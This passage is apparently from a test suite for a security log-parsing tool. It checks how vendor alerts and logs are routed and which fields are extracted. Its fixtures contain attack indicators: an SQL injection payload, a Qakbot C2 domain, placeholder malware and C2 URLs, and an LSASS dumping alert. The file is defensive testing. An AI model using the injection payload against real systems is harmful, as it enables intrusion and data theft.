  ok(decoy("file_size=1699999999").startsWith(String(inferredYear))
     || decoy("file_size=1699999999").startsWith(String(inferredYear - 1)),
    `3de: a byte count on another date is not a clock (got ${decoy("file_size=1699999999")})`);
  // …and one on the SAME month and day but nine hours from the header: a
  // different moment, so it says nothing about this event's year. (1688325600 is
  // 2023-07-02T19:20:00Z against a 10:25:00 header — the date guard alone lets
  // this through, so this assertion is what pins the skew guard.)
  ok(!decoy("job_started=1688325600").startsWith("2023"),
    `3de: an epoch hours from the header is a different moment (got ${decoy("job_started=1688325600")})`);
  // The same epoch moved to the header's own time IS the event's clock, and
  // must be believed — the skew guard has to be a window, not a blanket refusal.
  ok(decoy("evt=1688293500").startsWith("2023"),
    `3de: …but one that agrees with the header is (got ${decoy("evt=1688293500")})`);
  // A Kerberos ticket's authtime is a different fact on a different day. This
  // one goes through the `kerberos` parser rather than the changed path, so it
  // is a regression guard on the end-to-end result, not on the helper.
  ok(!yr("Jan 15 10:23:45 kdc01 krb5kdc[2314](info): AS_REQ (8 etypes) 10.0.0.5: ISSUE: "
         + "authtime 1673000000, etypes {rep=18}, jsmith@EXAMPLE.COM").startsWith("2023-01-06"),
    "3de: a ticket's authtime is not the log line's clock");
}

// ── 3df. The sentence the product wrote to say what happened ────────────────
//
// Swept for a vendor's own description / summary / details — prose the product
// wrote to state the finding — reaching neither message nor fields. Most hits
// were CVE reference text or remediation advice, which is the same on every
// record that cites the CVE and adds nothing per event. These four carried the
// finding itself, and in each case the title alone is a category.
{
  // Defender XDR: the title is "Suspicious credential dumping activity" — no
  // "lsass", no tool name — while evidence[0].fileName is procdump64.exe and the
  // description says "accessing LSASS memory". "LSASS Process Memory Accessed"
  // (critical) needs BOTH `lsass` and a dumping indicator, and the message had
  // neither: a real credential-dump detection, naming its tool, was dark.
  const xdr: any = parseLogLine(JSON.stringify({
    id: "da637472900382838869_1364969609", incidentId: 924524, severity: "High",
    status: "New", detectionSource: "WindowsDefenderAtp", category: "CredentialAccess",
    title: "Suspicious credential dumping activity",
    description: "A process was observed accessing LSASS memory in a manner consistent with credential theft tooling.",
    computerDnsName: "fin-ws-0421.corp.contoso.com", mitreTechniques: ["T1003.001"],
    relatedUser: { userName: "m.okafor", domainName: "CONTOSO" },
    evidence: [{ entityType: "File", sha1: "5f2b1c9a3d4e5f60718293a4b5c6d7e8f9012345",
      sha256: "9c1f44e0f3b24a8e9d7c5b6a1f0e2d3849a7b6c5d4e3f201928374655a1b2c3d",
      fileName: "procdump64.exe", filePath: "C:\\Users\\m.okafor\\Downloads" }] }));
  ok(/procdump64\.exe/.test(String(xdr?.message)) && /LSASS/i.test(String(xdr?.message)),
    `3df: the alert names its tool and what it touched (got ${xdr?.message})`);

  // Microsoft Sentinel: the alert NAME is a category, the Description is the
  // behaviour, and only the description says what was actually seen.
  const sent: any = parseLogLine(JSON.stringify({
    TenantId: "8f4a2c1d-3b7e-4d19-9c0a-2e5f6a7b8c9d", TimeGenerated: "2026-08-08T09:14:02Z",
    DisplayName: "Suspicious authentication activity", AlertName: "Suspicious authentication activity",
    AlertSeverity: "High", Description: "Multiple failed sign-ins followed by a success",
    ProviderName: "Azure Sentinel", VendorName: "Microsoft", ProductName: "Azure Sentinel",
    Status: "New", Tactics: "CredentialAccess", SystemAlertId: "9f2c-11ee", Type: "SecurityAlert" }));
  ok(/Multiple failed sign-ins followed by a success/.test(String(sent?.message)),
    `3df: Sentinel's description is the finding (got ${sent?.message})`);
  // `entities=0` was printed on every record carrying no entity list — a count
  // nobody supplied.
  ok(!/entities=0/.test(String(sent?.message)),
    `3df: no count is asserted where none was given (got ${sent?.message})`);

  // Cisco Talos: a threat-intel record exists to deliver an INDICATOR, and it
  // reached no iocs list at all — the one field the whole feed is for. The tags
  // and description carry the FAMILY; `threat=Malware` is a category so broad it
  // distinguishes nothing.
  const talos: any = parseLogLine(JSON.stringify({
    indicator: "invoice-payments-secure.example", type: "domain", threat_type: "Malware",
    confidence: 90, tags: ["banking-trojan", "qakbot"], last_updated: "2026-08-08T14:22:31Z",
    description: "Qakbot C2 domain observed in AP invoice-lure campaign" }));
  ok((talos?.iocs ?? []).includes("domain:invoice-payments-secure.example"),
    `3df: the indicator a TI feed exists to deliver is an indicator (got ${JSON.stringify(talos?.iocs)})`);
  ok(/qakbot/i.test(String(talos?.message)),
    `3df: …and the family it belongs to (got ${talos?.message})`);
  // A type this parser does not recognise must not be labelled as though it did.
  const talosOther: any = parseLogLine(JSON.stringify({
    indicator: "something-else", type: "file_hash", threat_type: "Malware", confidence: 50 }));
  ok((talosOther?.iocs ?? []).every((i: string) => !/^(ip|domain|url):/.test(i)),
    `3df: an unrecognised indicator type is not mislabelled (got ${JSON.stringify(talosOther?.iocs)})`);

  // Dragos: the summary is where the alert says what happened, and it names the
  // ORIGINATING workstation — which appears nowhere else in the record.
  const dragos: any = parseLogLine(JSON.stringify({
    asset: { ip: "10.80.4.51", name: "PLC-LINE4-07" },
    alert: { type: "Modbus Write to Coil from New Source", severity: "high",
      summary: "First-seen Modbus write to PLC-LINE4-07 from engineering workstation 10.80.4.19" },
    detected_at: "2026-08-08T14:22:31Z" }));
  ok(/10\.80\.4\.19/.test(String(dragos?.message)),
    `3df: the summary names the origin, and nothing else does (got ${dragos?.message})`);
  ok(!/protocol=(\s|$)/.test(String(dragos?.message)),
    `3df: no bare protocol= where the record carries none (got ${dragos?.message})`);
  // The monitored ASSET was filed as the source. In Dragos the asset is the OT
  // device the alert is ABOUT — here the PLC that was written TO — and calling
  // it the source inverts the direction and makes the victim look like the
  // attacker, which this repo's PowerShell 4104 parser already refuses to do.
  ok(dragos?.sourceIp !== "10.80.4.51",
    `3df: the PLC that was written to is not the source (got ${dragos?.sourceIp})`);
  ok(dragos?.destinationIp === "10.80.4.51",
    `3df: it is the destination (got ${dragos?.destinationIp})`);
  // …and an explicit src still wins over the asset fallback.
  const dragosSrc: any = parseLogLine(JSON.stringify({
    asset: { ip: "10.80.4.51", name: "PLC-LINE4-07" }, src: { ip: "10.80.4.19" },
    alert: { type: "Modbus Write to Coil from New Source", severity: "high" } }));
  ok(dragosSrc?.sourceIp === "10.80.4.19" && dragosSrc?.destinationIp === "10.80.4.51",
    `3df: a stated src is believed over the fallback (got ${dragosSrc?.sourceIp}/${dragosSrc?.destinationIp})`);

  // Orca: the title is a category, `details` names the file.
  const orca: any = parseLogLine(JSON.stringify({
    state: { alert_severity: "high", status: "open", created_at: "2026-08-08T14:22:31Z" },
    asset: { name: "pay-worker-14", cloud_account: "482915031744", cloud_provider: "aws" },
    title: "Malware found on compute instance", model: "Malware",
    details: "invoice_scan.exe sha256 7f83b165... flagged by 14 engines" }));
  ok(/invoice_scan\.exe/.test(String(orca?.message)),
    `3df: the record says WHAT was found (got ${orca?.message})`);
}

// ── 3dg. Vendors whose real records reach no vendor parser ──────────────────
//
// tests/parser-corpus.test.ts asserts that a record labelled with a vendor
// reaches that vendor's parser. Its generic-parser list was an EXACT-match set
// containing "kv", and the generic key-value parser reports itself as
// "kv-generic" — so six labelled vendor cases fell through to it and the gate
// passed for years. Fixed there; pinned here, because each of the three vendors
// was gated on a product-name token its real records do not carry.
{
  // Zscaler's NSS web feed names no product and uses the flat NSS field names,
  // so it reached the generic parser: source "kv", category "firewall", and
  // `threatname` — the malware family on a blocked record — extracted nowhere.
  const zia: any = parseLogLine(
    'datetime="2026-07-02 14:23:11" user="jdoe@example.com" action="Blocked" reason="Malware" '
    + 'url="http://malware.example.com/x.exe" urlcategory="Malware Sites" '
    + 'urlsupercategory="Security Risk" appname="General Browsing" clientip="10.10.10.10" '
    + 'serverip="203.0.113.9" requestmethod="GET" responsecode="403" useragent="Mozilla/5.0" '
    + 'threatname="Win32.Trojan.Generic" department="IT"');
  ok(zia?.parserUsed === "parseZscalerZIASyslog",
    `3dg: the ZIA web feed reaches the ZIA parser (got ${zia?.parserUsed})`);
  ok(zia?.category === "web_security" && zia?.fields?.threatName === "Win32.Trojan.Generic",
    `3dg: …with the malware family it named (got ${zia?.category}/${JSON.stringify(zia?.fields)})`);
  // Zscaler writes the literal "None" when there is no threat; that is not one.
  const ziaClean: any = parseLogLine(
    'datetime="2026-07-02 14:26:40" user="asmith@example.com" action="Allowed" reason="Allowed" '
    + 'url="https://www.example.com/" urlcategory="Professional Services" '
    + 'urlsupercategory="Business and Economy" appname="General Browsing" clientip="10.10.10.11" '
    + 'serverip="93.184.216.34" threatname="None" department="Sales"');
  ok(!ziaClean?.fields?.threatName && ziaClean?.level === "info",
    `3dg: threatname="None" is not a threat (got ${JSON.stringify(ziaClean?.fields)})`);

  // FortiWeb identifies itself by device_id=FV- (its model prefix) and log_id=,
  // and spells the event type=/subtype=, not main_type=/sub_type=.
  const fweb: any = parseLogLine(
    'date=2026-07-02 time=14:23:11 device_id=FV-1KD3R16800012 log_id=20000010 type=attack '
    + 'subtype="waf_signature_detection" pri=alert severity_level=High proto=tcp service=https '
    + 'action=Alert_Deny policy="prod_web" src=203.0.113.44 src_port=51022 dst=10.0.0.80 '
    + 'dst_port=443 http_method=post http_url="/index.php" msg="SQL Injection detected in parameter"');
  ok(fweb?.parserUsed === "fortiweb-syslog",
    `3dg: a FortiWeb attack log reaches FortiWeb (got ${fweb?.parserUsed})`);
  // Routing a record to its own parser must not COST detections: the generic
  // dump exposed the vendor's msg=, the protocol and the port, and the first
  // version of this fix dropped all three and lost four rule matches.
  ok(/SQL Injection detected in parameter/.test(String(fweb?.message)),
    `3dg: FortiWeb's own description of the attack survives (got ${fweb?.message})`);
  ok(/dport=443/.test(String(fweb?.message)) && /proto=tcp/i.test(String(fweb?.message)),
    `3dg: …and the port and protocol a firewall rule pivots on (got ${fweb?.message})`);
  ok(fweb?.destinationIp === "10.0.0.80" && fweb?.port === 443
     && fweb?.fields?.findingType === "waf_signature_detection",
    `3dg: …as columns (got ${fweb?.destinationIp}/${fweb?.port}/${JSON.stringify(fweb?.fields)})`);
  // …and one match this record SHOULD lose. While it was being dumped raw, the
  // "Log Injection Attack" rule matched it through `log.*inject` — because the
  // dump contained `log_id=20000010` and, much later, the word "Injection". A
  // device field named log_id followed by an unrelated SQLi finding is not a
  // log-injection attack; the unbounded `.*` simply spanned the gap. Writing a
  // purposeful message instead of echoing the line removed the false positive,
  // and it must stay removed.
  {
    const li = (OUT_OF_BOX_RULES as any[]).find((r) => r?.name === "Log Injection Attack");
    const tests = (li?.conditions ?? []).filter((c: any) => c?.field === "message").map((c: any) => {
      const v = String(c.value); const b = v.replace(/^\(\?i\)/, "");
      const re = new RegExp(b, "i");
      return c.operator === "not_regex" ? (m: string) => !re.test(m) : (m: string) => re.test(m);
    });
    ok(tests.length > 0 && !tests.every((t: any) => t(String(fweb?.message))),
      `3dg: a SQLi WAF record is not a log-injection attack (got ${fweb?.message})`);
  }

  // Proofpoint PPS had no parser at all. The nearest Proofpoint syslog parsers
  // are for OTHER products (TAP, Security Awareness, Essentials), and widening
  // one of those would be a wrong-product claim.
  const pps: any = parseLogLine(
    "2026-07-02T15:07:11.220110+00:00 mx2 pfilter[24990]: rprt s=xyz9988 mod=session cmd=rcpt "
    + 'connection=aabbccdd hops-ip=193.29.13.44 module=access rule=reject action=reject '
    + 'reason="Recipient rejected: user unknown"');
  ok(pps?.parserUsed === "parseProofpointPpsSyslog",
    `3dg: a PPS filter log reaches its own parser (got ${pps?.parserUsed})`);
  ok(pps?.sourceIp === "193.29.13.44" && pps?.action === "block",
    `3dg: the connecting MTA and PPS's own verdict (got ${pps?.sourceIp}/${pps?.action})`);
  ok(pps?.fields?.failureReason === "Recipient rejected: user unknown",
    `3dg: …and why it refused (got ${JSON.stringify(pps?.fields)})`);
  // A message PPS let through is not a refusal.
  const ppsOk: any = parseLogLine(
    "2026-07-02T14:22:31.481920+00:00 mx1 filter_instance1[24815]: rprt s=abcd1234 mod=session "
    + "cmd=data connection=e5f6a1b2 hops-ip=203.0.113.45 msg=1of1 fromorg=example.net "
    + "routes=default,acl-known-open module=access rule=allowed action=continue");
  ok(ppsOk?.action === "allow" && ppsOk?.level === "info",
    `3dg: action=continue is not a block (got ${ppsOk?.action}/${ppsOk?.level})`);

  // Confluence reads author/page/content as OBJECTS; the audit shape sends
  // strings. `obj.author?.accountId` on a string is undefined, so the chain fell
  // through to `userId` — a NUMBER — and the record reported `author=1` with an
  // empty user column, because a numeric id is not a user.
  const conf: any = parseLogLine(JSON.stringify({
    type: "page", eventType: "page_viewed", event: "page_viewed", author: "jdoe",
    userId: 1, spaceKey: "FIN", space: "Finance", page: "Q3 Forecast",
    content: "…", ip: "10.0.0.5" }));
  ok(conf?.user === "jdoe",
    `3dg: the record names the person, not a row number (got ${conf?.user})`);
  ok(/page="Q3 Forecast"/.test(String(conf?.message)),
    `3dg: …and the page an audit record exists to identify (got ${conf?.message})`);
  ok(!/author=1\b/.test(String(conf?.message)) && !/page=""/.test(String(conf?.message)),
    `3dg: no numeric author and no empty page (got ${conf?.message})`);

  // Zscaler ZIA JSON: `deviceName` is in the parser's own guard and reached no
  // column, so every ZIA web record arrived with no host attribution.
  const ziaJson: any = parseLogLine(JSON.stringify({
    url: "http://malware-c2.example/beacon", action: "Blocked", time: "2026-08-01T10:00:00Z",
    user: "jdoe@acme.example", clientip: "203.0.113.5", deviceName: "WKS-4412" }));
  ok(ziaJson?.hostname === "WKS-4412",
    `3dg: the device a ZIA record names is the host (got ${ziaJson?.hostname})`);
}

// ── 3dh. A guard that exists in only one of the two places ──────────────────
//
// Every parser here is called through a pre-filter in logParsers.ts that
// repeats its guard, and the file says so: "widening the parser alone is dead
// code, because this pre-filter decides whether it is ever called." The
// converse is the danger, and it had no check: a parser whose vendor test lives
// ONLY in the pre-filter is safe for exactly as long as nothing else calls it.
//
// Found by probing every exported parser directly against the 1961 labelled
// corpus records and counting how many OTHER vendors each would claim. Broad
// FORMAT parsers (CEF, RFC-3164, iptables, VPC flow) legitimately match many
// vendors and dispatch order is the right answer for them. These three are
// vendor parsers, and each was one call path away from claiming records it has
// no business reading — this tree has already had an Orca finding claimed by
// the Claroty parser.
{
  const claims = (fn: (l: string) => any, line: string) => { try { return !!fn(line); } catch { return false; } };

  // Claroty/Dragos carried a comment saying it was "ANDed with the vendor test
  // above" — and there was no vendor test above. Its own guard was "does the
  // line contain the word alert, threat, policy or asset", which claimed 241
  // other labelled vendors.
  {
    const claroty = parseClarotyDragosSyslog;
    ok(!claims(claroty, "2026-07-20T07:00:00Z gcp cloud-armor securityPolicy=prod-waf-policy "
      + "outcomeReason=DENY_403 srcIp=203.0.113.9 threat=sqli"),
      "3dh: the OT parser does not claim a GCP Cloud Armor record");
    ok(!claims(claroty, "2026-08-08T14:22:31Z epo TrellixePO: threat=Trojan.Generic action=deleted "
      + "asset=WKS-01 policy=Standard"),
      "3dh: …nor a Trellix ePO threat record");
    // …and it must still claim its own.
    ok(claims(claroty, "2026-08-08T14:22:31Z dragos DragosPlatform: detection_id=D-9001 quad=CONFIGURATION "
      + "asset=PLC-LINE4-07 severity=critical alert_type=\"Modbus Write\""),
      "3dh: …while still claiming a Dragos detection");
  }

  // Barracuda's guard accepted the generic mail-pipeline words RECV/SCAN/SEND/
  // QUEUE, which every MTA emits, plus an `@` — which every mail log has.
  {
    const barracuda = parseBarracuda;
    ok(!claims(barracuda, "Aug  8 14:22:31 mail-relay-01 postfix/smtpd[48221]: NOQUEUE: reject: "
      + "RCPT from unknown[203.0.113.9]: 554 5.7.1 <spam@evil.example>: Relay access denied"),
      "3dh: the Barracuda parser does not claim a Postfix record");
    ok(claims(barracuda, "Aug  8 14:22:31 barracuda inbound/pass[9921]: 198.51.100.90 1720000000-abc123 "
      + "- - 1/0.85 SCAN - 1 - Score 3.2 - - user@example.com sender@partner.example"),
      "3dh: …while still claiming its own");
  }

  // Sophos accepted any ONE of device= / log_type= / srcip= — and `srcip=`
  // alone belongs to no vendor.
  {
    const sophos = parseSophos;
    ok(!claims(sophos, 'date=2026-07-02 time=10:15:42 devname="FGT-100F" devid="FGT100FTK20001234" '
      + 'logid="0000000013" type="traffic" subtype="forward" level="notice" srcip=10.1.10.15 dstip=142.250.72.14'),
      "3dh: the Sophos parser does not claim a FortiGate traffic log");
    ok(claims(sophos, 'device="SFW" date=2026-08-08 time=14:22:31 log_type="Firewall" '
      + 'log_subtype="Denied" srcip=10.44.9.71 dstip=203.0.113.45 dst_port=443 protocol="TCP"'),
      "3dh: …while still claiming a Sophos XG firewall record");
  }
}

// ── 3di. `port` holding the client's ephemeral port ─────────────────────────
//
// A previous round swept for this and reported ZERO — but that sweep matched
// only explicit `src_port=` / `dst_port=` keys, and AWS load-balancer logs
// encode the pair POSITIONALLY as `client:port target:port`. The shape was
// invisible to it. Re-swept over the positional form, one parser was filing the
// client's ephemeral port as the service port on every record.
//
// This is worse than an empty column: it looks populated, so a port pivot or a
// port-based rule gets a confident wrong answer, and no two requests agree
// because the client picks a new number every time.
{
  const alb: any = parseLogLine(
    "https 2026-06-30T14:00:00.123456Z app/my-alb/50dc6c495c0c9188 203.0.113.99:52134 "
    + '10.0.1.20:443 0.001 0.045 0.000 200 200 512 1024 "GET https://api.example.com:443/v1/users '
    + 'HTTP/2.0" "Mozilla/5.0" ECDHE-RSA-AES128-GCM-SHA256 TLSv1.2');
  ok(alb?.port === 443,
    `3di: an ALB record reports the SERVICE port, not the browser's (got ${alb?.port})`);
  ok(alb?.sourceIp === "203.0.113.99" && alb?.destinationIp === "10.0.1.20",
    `3di: …with the two ends the right way round (got ${alb?.sourceIp}/${alb?.destinationIp})`);
  // The client port is a real fact, just not the service port — keep it, in a
  // field that says what it is.
  ok(alb?.fields?.sourcePort === "52134",
    `3di: the client port is kept, correctly named (got ${JSON.stringify(alb?.fields)})`);

  // Classic ELB omits the leading type token and must work the same way.
  const elb: any = parseLogLine(
    "2026-06-30T14:05:11.111111Z my-loadbalancer 192.0.2.44:2817 10.0.0.5:80 0.000073 0.001048 "
    + '0.000057 200 200 0 29 "GET http://www.example.com:80/ HTTP/1.1" "curl/7.88.1" - -');
  ok(elb?.port === 80,
    `3di: a Classic ELB record too (got ${elb?.port})`);

  // A 5xx must still be readable as one — the status code is the verdict here.
  const bad: any = parseLogLine(
    "https 2026-08-08T14:22:31.847292Z app/pay-prod-alb/9f3c1b2d8e7a44c1 203.0.113.72:51844 "
    + '10.244.3.17:8080 0.002 0.083 0.001 502 502 412 87 "POST https://shop.acme.example:443/api/v1/orders '
    + 'HTTP/2.0" "Mozilla/5.0 (X11; Linux x86_64)"');
  ok(bad?.port === 8080 && bad?.fields?.statusCode === "502" && bad?.level === "error",
    `3di: the target port and the status it answered (got ${bad?.port}/${JSON.stringify(bad?.fields)}/${bad?.level})`);
}

// ── 3dj. One vendor, two shapes, two different answers ──────────────────────
//
// Swept every vendor family that appears in the corpus BOTH as JSON and as text
// and compared which typed columns each shape fills. Most differences are
// legitimate — the two shapes often carry different events — but where they
// describe the SAME event the thinner one is a gap: a filter returns the estates
// that happen to ship the richer format and silently omits the rest. This is the
// third and fourth instance of the pattern, after Defender and Juniper SRX.
{
  // A UniFi gateway writes DROP; the verdict list had `block` and not `drop`,
  // so `msg="WAN_LOCAL rule DROP"` came out level=info with NO action at all.
  // Both sibling shapes of the same event get it right — the syslog parser sets
  // deny/allow, and the same drop shipped as an iptables kernel line gives
  // action=block, level=warn.
  const uniJson: any = parseLogLine(JSON.stringify({
    sw: "UDM-Pro", subsystem: "wan", src_ip: "203.0.113.77",
    msg: "WAN_LOCAL rule DROP", key: "EVT_GW_WANTransition",
    datetime: "2026-07-22T10:30:00Z" }));
  ok(uniJson?.action === "block" && uniJson?.level === "warn",
    `3dj: a UniFi drop is a drop in the JSON shape too (got ${uniJson?.action}/${uniJson?.level})`);
  // …and the text shape of the same event still agrees.
  const uniText: any = parseLogLine(
    'Aug  8 14:22:31 USG-Pro-4 kernel: [WAN_LOCAL-D-4001] DESCR="Drop invalid state" IN=eth0 '
    + "OUT= MAC=38:f9:d3:4b:a2:11 SRC=203.0.113.99 DST=198.51.100.2 LEN=60 TTL=64 "
    + "PROTO=TCP SPT=55123 DPT=22");
  ok(uniText?.action === "block" && uniText?.level === "warn",
    `3dj: …as it always did (got ${uniText?.action}/${uniText?.level})`);
  // A UniFi event that is NOT a drop must not gain a verdict.
  const uniOk: any = parseLogLine(JSON.stringify({
    sw: "UDM-Pro", subsystem: "wlan", msg: "Client connected to SSID corp",
    key: "EVT_WU_Connected", datetime: "2026-07-22T10:31:00Z" }));
  ok(!uniOk?.action && uniOk?.level === "info",
    `3dj: a routine association invents no verdict (got ${uniOk?.action}/${uniOk?.level})`);

  // Imperva's JSON parser emitted NO fields at all, so the post-parse extractor
  // was left to guess them out of the SERIALISED JSON — and it reads `url=` only
  // as far as the first space. On a WAF record the URL is the attack, and
  // `/search?q=1' OR '1'='1` was filed as `/search?q=1'`: the injection payload,
  // which is the entire content of the alert, cut off at the quote.
  const imp: any = parseLogLine(JSON.stringify({
    product: "Imperva SecureSphere", attack_type: "SQLi", client_ip: "198.51.100.77",
    url: "/search?q=1' OR '1'='1", action: "block", severity: "critical",
    country: "US", timestamp: "2026-07-21T17:00:00Z" }));
  ok(imp?.fields?.requestUrl === "/search?q=1' OR '1'='1",
    `3dj: the payload survives, not just the part before the space (got ${JSON.stringify(imp?.fields?.requestUrl)})`);
  ok(/OR '1'='1/.test(String(imp?.message)),
    `3dj: …and the message is not cut at 60 characters (got ${imp?.message})`);
  ok(imp?.fields?.findingType === "SQLi" && imp?.fields?.vendorSeverity === "critical",
    `3dj: the attack class and severity are columns (got ${JSON.stringify(imp?.fields)})`);
}

// ── 3dk. One person, stored as two ──────────────────────────────────────────
{
  // A Windows domain name cannot contain a backslash, so `CORP\\jdoe` is never a
  // principal — it is an escaping artifact from transport. But it is a DIFFERENT
  // STRING from `CORP\jdoe`, so the same person lands in storage twice: a rule
  // grouped by user counts one principal as two and neither half reaches its
  // threshold, and a search for the account returns half its activity.
  //
  // Eight parsers across unrelated vendors produced it on the corpus — Cortex
  // XDR over CEF and over LEEF, SentinelOne, McAfee ePO, McAfee ENS, ESET,
  // Windows Defender and Cisco ISE — so it is not one source's quirk. Fixed in
  // `safeUser`, the chokepoint every parser's user column already goes through.
  const cef: any = parseLogLine(
    "CEF:0|Palo Alto Networks|Cortex XDR|3.0|Behavioral Threat|Behavioral Threat detected|9|"
    + "externalId=305122 rt=1687900000000 shost=WIN10-ENG-05 suser=acme\\\\rgreen "
    + "deviceProcessName=excel.exe cs1Label=action cs1=Blocked");
  ok(cef?.user === "rgreen" && cef?.fields?.userDomain === "acme",
    `3dk: one backslash, one principal (got ${JSON.stringify(cef?.user)})`);
  // A single backslash is untouched — this collapses runs, it does not rewrite
  // a valid name.
  const single: any = parseLogLine(
    "CEF:0|Palo Alto Networks|Cortex XDR|3.0|Behavioral Threat|Behavioral Threat detected|9|"
    + "externalId=305123 shost=WIN10-ENG-06 suser=acme\\rgreen cs1Label=action cs1=Blocked");
  ok(single?.user === "rgreen" && single?.fields?.userDomain === "acme",
    `3dk: a valid DOMAIN\\user is unchanged (got ${JSON.stringify(single?.user)})`);

  // RADIUS extracted the user three ways and sent only the FIRST through
  // safeUser, so the two fallbacks were exempt from both the placeholder filter
  // and this normalisation.
  const rad: any = parseLogLine(
    "Jul  2 14:44:00 ise-psn01 CISE_Passed_Authentications 0000012345 1 0 2026-07-02 "
    + "14:44:00.221 +00:00 8891234567 5200 NOTICE Passed-Authentication: "
    + "Authentication succeeded, UserName=corp\\\\rphillips NAS-IP-Address=10.4.1.1");
  ok(rad?.user === "rphillips" && rad?.fields?.userDomain === "corp",
    `3dk: RADIUS normalises too (got ${JSON.stringify(rad?.user)})`);
  // …and the fallback branch must now reject a placeholder rather than file it.
  const radPlaceholder: any = parseLogLine(
    "Jul  2 14:45:00 radius-01 radiusd[1122]: Login incorrect: [-] (from client wlc01 port 0)");
  ok(!radPlaceholder?.user,
    `3dk: a placeholder is not a user on the fallback branch either (got ${JSON.stringify(radPlaceholder?.user)})`);

  // Trend Micro serves two products from one parser, and the fields read were
  // Apex One's. DEEP SECURITY names the finding `MalwareName`, which reached
  // nothing — an AntiMalwareEvent reduced to the two words "AntiMalwareEvent",
  // with the malware family, the only thing distinguishing one detection from
  // another, in no message and no column.
  const ds: any = parseLogLine(JSON.stringify({
    ProductName: "Trend Micro Deep Security", HostAgentVersion: "20.0.0-3445",
    ManagerHostName: "dsm-prod-01", EventType: "AntiMalwareEvent", RiskLevel: "High",
    ScanType: "Real Time", HostName: "FIN-WS-014", MalwareName: "Eicar_test_file",
    LogDate: "2026-08-08T09:14:02Z" }));
  ok(/Eicar_test_file/.test(String(ds?.message)),
    `3dk: Deep Security names the malware it found (got ${ds?.message})`);
  ok(ds?.fields?.threatName === "Eicar_test_file",
    `3dk: …as a column to pivot on (got ${JSON.stringify(ds?.fields)})`);
}

// ── 3dl. The parent process, and the model that fired ───────────────────────
//
// Same shape-asymmetry sweep, two more families.
{
  // Sysmon's NATIVE format is Windows event XML, and that shape emitted no
  // `fields` at all while its NXLog/JSON sibling emits four. Worse, ParentImage
  // was never extracted anywhere — not the message, not a column, not a field.
  // On a process-create record the parent IS the finding: "explorer.exe spawned
  // invoice_scan.exe out of Downloads" and "a build agent spawned it" are the
  // same child and different events, and every process-chain rule is written on
  // the pair.
  const sysXml: any = parseLogLine(
    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
    + "<Provider Name='Microsoft-Windows-Sysmon' Guid='{5770385f-c22a-43e0-bf4c-06f5698ffbd9}'/>"
    + "<EventID>1</EventID><TimeCreated SystemTime='2026-08-08T14:22:31.847Z'/>"
    + "<Computer>FIN-WS-2214.corp.example</Computer></System><EventData>"
    + "<Data Name='Image'>C:\\Users\\amcguire\\Downloads\\invoice_scan.exe</Data>"
    + "<Data Name='CommandLine'>invoice_scan.exe /S</Data>"
    + "<Data Name='User'>CORP\\amcguire</Data>"
    + "<Data Name='Hashes'>SHA256=7F83B1657FF1FC53B92DC18148A1D65DFC2D4B1FA3D677284ADDD200126D9069</Data>"
    + "<Data Name='ParentImage'>C:\\Windows\\explorer.exe</Data></EventData></Event>");
  ok(sysXml?.parserUsed === "sysmon",
    `3dl: the XML still routes to sysmon (got ${sysXml?.parserUsed})`);
  ok(/parent=C:\\Windows\\explorer\.exe/.test(String(sysXml?.message)),
    `3dl: the parent reaches the message (got ${sysXml?.message})`);
  ok(sysXml?.fields?.parentProcess === "C:\\Windows\\explorer.exe"
     && sysXml?.fields?.processName === "C:\\Users\\amcguire\\Downloads\\invoice_scan.exe"
     && sysXml?.fields?.commandLine === "invoice_scan.exe /S"
     && sysXml?.fields?.eventId === 1,
    `3dl: …and the same four columns its JSON sibling fills (got ${JSON.stringify(sysXml?.fields)})`);
  // The command line still LEADS the message — the change is additive, so
  // nothing that matched the old image-only text stops matching.
  ok(String(sysXml?.message).startsWith("invoice_scan.exe /S"),
    `3dl: the command line still leads (got ${sysXml?.message})`);
  // A Sysmon event with no parent must not gain an empty one.
  const sysNoParent: any = parseLogLine(
    "<Event><System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>3</EventID>"
    + "<Computer>WKS-01</Computer></System><EventData>"
    + "<Data Name='Image'>C:\\Windows\\System32\\svchost.exe</Data>"
    + "<Data Name='DestinationIp'>10.0.0.5</Data></EventData></Event>");
  ok(!/parent=/.test(String(sysNoParent?.message)) && !sysNoParent?.fields?.parentProcess,
    `3dl: no parent is invented where the record has none (got ${sysNoParent?.message})`);

  // Darktrace: the model name IS the detection identity. The chain read
  // `model.then.name` and `model.now.name` — added when this exact "anomaly"
  // fallback was last fixed — but not the plain `model.name` the API returns
  // for a breach that is not a then/now transition, so that record still fell
  // through to the literal "anomaly" and every breach produced an identical
  // message.
  const dt: any = parseLogLine(JSON.stringify({
    pbid: 123456, time: 1751465000000,
    model: { name: "Compromise / SMB Session Bruteforce", phid: 789 },
    score: 0.85, device: { ip: "192.168.5.20", hostname: "workstation05", did: 4521 },
    triggeredComponents: [{ cbid: 1, metric: { name: "smbwriteshare" } }],
    commentCount: 0, acknowledged: false }));
  ok(/Compromise \/ SMB Session Bruteforce/.test(String(dt?.message)),
    `3dl: the model that fired is named (got ${dt?.message})`);
  ok(!/anomaly/.test(String(dt?.message)),
    `3dl: …not the fallback literal (got ${dt?.message})`);
  ok(dt?.fields?.findingType === "Compromise / SMB Session Bruteforce",
    `3dl: …and it is a column (got ${JSON.stringify(dt?.fields)})`);
  // A breach that genuinely names no model still gets the fallback rather than
  // an empty gap.
  const dtBare: any = parseLogLine(JSON.stringify({
    pbid: 7, time: 1751465000000, score: 0.4,
    device: { ip: "10.0.0.9", hostname: "wks-9", did: 9 } }));
  ok(/anomaly/.test(String(dtBare?.message)),
    `3dl: a model-less breach still says something (got ${dtBare?.message})`);
}

// ── 3dm. The scanned host is not the scanner ────────────────────────────────
{
  // NSX's guard REQUIRES `action` and its level READS it — and then the verdict
  // column was left empty. A distributed-firewall DROP arrived with no action at
  // all, so a query for blocked traffic missed every one while the message said
  // "DROP" three characters away.
  const nsx: any = parseLogLine(JSON.stringify({
    source: "vmware-nsx", action: "DROP", src: "10.5.5.5", dst: "10.5.6.6",
    dport: "445", proto: "TCP", rule: "1099" }));
  ok(nsx?.action === "block",
    `3dm: an NSX DROP states its verdict (got ${nsx?.action})`);
  // NSX's `rule: "1099"` is a rule number, so it is pinned on `ruleId`.
  ok(nsx?.fields?.ruleId === "1099",
    `3dm: …and which rule dropped it (got ${JSON.stringify(nsx?.fields)})`);
  // An ACCEPT is not a block.
  const nsxOk: any = parseLogLine(JSON.stringify({
    source: "vmware-nsx", action: "ACCEPT", src: "10.5.5.5", dst: "10.5.6.6",
